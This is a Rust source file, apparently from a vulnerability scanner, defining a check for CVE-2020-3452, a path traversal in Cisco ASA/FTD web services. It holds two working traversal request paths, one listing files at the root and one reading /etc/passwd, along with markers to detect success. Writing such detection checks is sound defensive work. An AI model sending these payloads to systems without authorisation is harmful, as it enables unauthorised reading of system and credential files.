use crate::checks::{probe_paths, Check, Meta, RunContext};
use crate::verdict::CheckResult;

pub struct CiscoTraversal;

static META: Meta = Meta {
    id: "cve-2020-3452",
    cve: "CVE-2020-3452",
    title: "Cisco ASA/FTD web services path traversal",
    description: "Probes the +CSCOU and +CSCOT traversal path pair and looks for passwd or file listing markers.",
};

fn paths() -> Vec<String> {
    vec![
        "/+CSCOU+/../+CSCOE+/files/file_list.json?path=%2F".to_string(),
        "/+CSCOT+/oem-custom-logo.dtd?/../../../../../etc/passwd".to_string(),
    ]
}

impl Check for CiscoTraversal {
    fn id(&self) -> &'static str {
        META.id
    }

    fn cve(&self) -> &'static str {
        META.cve
    }

    fn title(&self) -> &'static str {
        META.title
    }

    fn description(&self) -> &'static str {
        META.description
    }

    fn run(&self, ctx: &RunContext) -> CheckResult {
        probe_paths(ctx, &META, &paths(), &["root:x:0:", "\"mode\":"])
    }
}
